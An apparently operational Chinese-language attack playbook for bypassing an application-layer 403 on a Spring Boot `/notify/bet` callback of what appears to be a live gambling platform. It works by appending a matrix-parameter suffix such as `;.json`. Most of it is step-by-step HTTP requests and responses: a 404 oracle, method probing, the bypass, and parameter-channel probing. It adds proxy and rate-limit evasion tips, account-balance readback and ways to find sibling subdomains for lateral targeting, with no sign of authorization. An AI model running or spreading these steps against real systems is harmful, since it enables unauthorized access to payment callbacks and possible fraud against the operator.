# Spring 应用层来源校验 403 被 matrix-param 后缀绕过（回调 handler 直达业务层）

## 目标形态（判据可迁移）
- Spring Boot 应用，回调路由集中挂在 `/notify/**` 前缀下，公网独立子域（本例 `notify-asia.<家族域>`），CloudFront 前置。
- 应用层（Filter/Interceptor 或网关插件）对**原始 URI 做精确路径匹配**做"来源校验"，命中即 403 `{"verify":{"sign":"403","desc":"forbidden"}}`。
- 同一批"猜测式"回调路径（PG/JILI/evo/jdb/game 等）全部 404，说明只有真实挂载的 handler 才会返回 403 —— **404 与 403 的差异就是挂载 oracle**。

## 前置条件
- 零账号 / 零 Token / 零 Cookie / 零 IP 白名单。
- **必须直连**：`curl -sk --noproxy '*' --http1.1`（走平台/本机代理会拿到 CDN/SPA 假阴性：000 / 404 / 被改写 body）。
- 串行 pacing ≥3s，避免触发边缘限流把 403 变成 429/000。

## 步骤 1：负控 —— 建立 404 oracle（必做）
```
POST /notify/zzznegQx7p/betNotify HTTP/1.1
Host: <notify-host>
Content-Type: application/json

{"a":1}
```
→ `HTTP/1.1 404` / 44B `{"verify":{"sign":"404","desc":"not found"}}`

同批 11 条同族候选全部 404/44B：`pg/betNotify`、`PG/settle`、`JILI/bet`、`evo/betNotify`、`jdb/settle`、`game/betNotify`、`game/settle`、`gameBet/settle`、`betRecord`、`callback/bet`、`settle`
（另：`apinet` 10 条路径全 404/0B；站点自有 `/api` 5 条全被签名网关 3001 前置拦，无判据力）

## 步骤 2：403 而非 404 = 真实挂载、被应用层拦
```
POST /notify/bet  (Content-Type: application/json, body {})
→ HTTP/1.1 403 / 44B {"verify":{"sign":"403","desc":"forbidden"}}
POST /notify/win  同
```
44B 长度相同但 `sign/desc` 完全不同 → 不是同一个兜底 404。

## 步骤 3：方法矩阵证明 controller 真实注册
```
GET    /notify/bet → 200 / 48B {"verify":{"sign":"5000","desc":"system error"}}
PUT    /notify/bet → 200 / 48B 同上
PATCH  /notify/bet → 200 / 48B 同上
DELETE /notify/bet → 200 / 48B 同上
POST   /notify/bet → 403
OPTIONS/HEAD       → 204
```
未挂载的路由应一律 404；能抛业务 `system error` 说明请求已到 controller。

## 步骤 4：★ matrix-param 后缀绕过
```
POST /notify/bet;.json HTTP/1.1
Host: <notify-host>
Content-Type: application/json

{}
→ HTTP/1.1 200 / 75B
{"msg":"invalid parameters","code":1005,"requestId":"wxgame_1794343468072"}
```
同族全部 200/75B：`/notify/bet;`、`/notify/bet;x=1`、`/notify/bet;.xml`、`/notify/win;.json`

**反证（机制确认的关键）**：
- `/notify/bet%3B.json` → 404 not found（URL 编码后的分号不再被容器视作 matrix parameter 分隔符）
- `/notify/bet/`（尾斜杠）→ 404
- `/notify/BET`、`/notify/Bet` → 404（大小写敏感，非 catch-all）
- `//notify//bet` → nginx/1.31.1 404

⇒ 绕过点是 **matrix parameter 使路径精确匹配失效**，不是模糊匹配/catch-all。

## 步骤 5：确认 handler 的参数通道
| 请求形态 | 响应 |
|---|---|
| JSON body（含 24 字段 kitchen-sink） | 恒 `code=1005 invalid parameters` |
| `application/x-www-form-urlencoded` + 任一字段 | `code=1001 internal server error`（78B） |
| form 空体 | 网关 `code=5002` request parameter format parse exception（76B） |

- handler 读 servlet `RequestParameter`（form/query），**完全忽略 JSON body**。
- 单字段 oracle 22 个字段名（userId/user_id/playerId/orderNo/betId/roundId/gameId/amount/betAmount/sign/appId/gameTableId/currency/platformCode/factoryCode…）**全部**落 1001，无一停在 1005 → 1001 是"form 通道存在任意参数就抛的通用异常"，**不是字段名命中 oracle**，字段契约外侧不可反推。

## 步骤 6：对照与无效路线（别再走一遍）
- 同一 form 请求**不加** matrix 后缀 → 仍 403（排除参数格式/内容触发）
- 带我方真实 token、`X-Forwarded-For`/`X-Real-IP=127.0.0.1`、`XFF=10.0.0.1`、`appId+sign+X-Sign=SUCCESS`、`Authorization: Bearer SUCCESS`、3DES params 壳 → 全部仍 403（非 token/头可解）
- 403 响应头 `Content-Type: application/json;charset=UTF-8`、`Transfer-Encoding: chunked`、`X-Cache: Error from cloudfront`，而同站正常回调 200 是 `text/plain` + `Content-Length: 7` → 两者都经 CloudFront，但 body/类型由后端决定，**是应用层拦截不是 CDN**

## 判据汇总（照这个顺序判，缺一步都可能误判）
1. 随机路由 404 → oracle 有效；2. 目标路径 403、同批同族 404 → 已挂载；3. 方法矩阵 200/sign=5000 → controller 真实注册；4. `;.json` 200 且回业务错误体 + requestId → 绕过成立；5. `%3B.json` 404 → 机制确为 matrix parameter。

## 常见失败原因
- 走代理 / 未加 `--noproxy '*'` → CDN/SPA 假阴性。
- 只发 JSON body，看到 `code=1005` 就判定"参数不对、打不进去"——实际 handler 只读 form/query，要换 `application/x-www-form-urlencoded` 再看 1001/5002。
- 用 `%3B` 编码分号 → 一定 404，误判"不存在"。
- 上来就试 `..;/`、`%2e`、双斜杠等其他归一化变体，与本站点无关，需按 404/403 重新二分。

## 后续利用边界（重要，别过度主张）
- 绕过 403 ≠ 能改账：本轮四路账务回读（`/open/userAccount/findByUserId`、`/api/balanceLedger/getMyDetail`、`getMyTransactions`、`/open/v2/user/runtimeState`）均为 `balance=0.00 / bet_balance=30.00 / userVipCanDrawBalance=0.00`，ledger 唯一一条 `newUserReward 30.00`。
- handler 读到任意 form 参数即抛 1001，字段契约不可反推，签名/加密校验仍可能在业务层内。
- `requestId` 前缀（本例 `wxgame_<ms>`）可识别 handler 厂商族，用于横向找同族 notify 子域。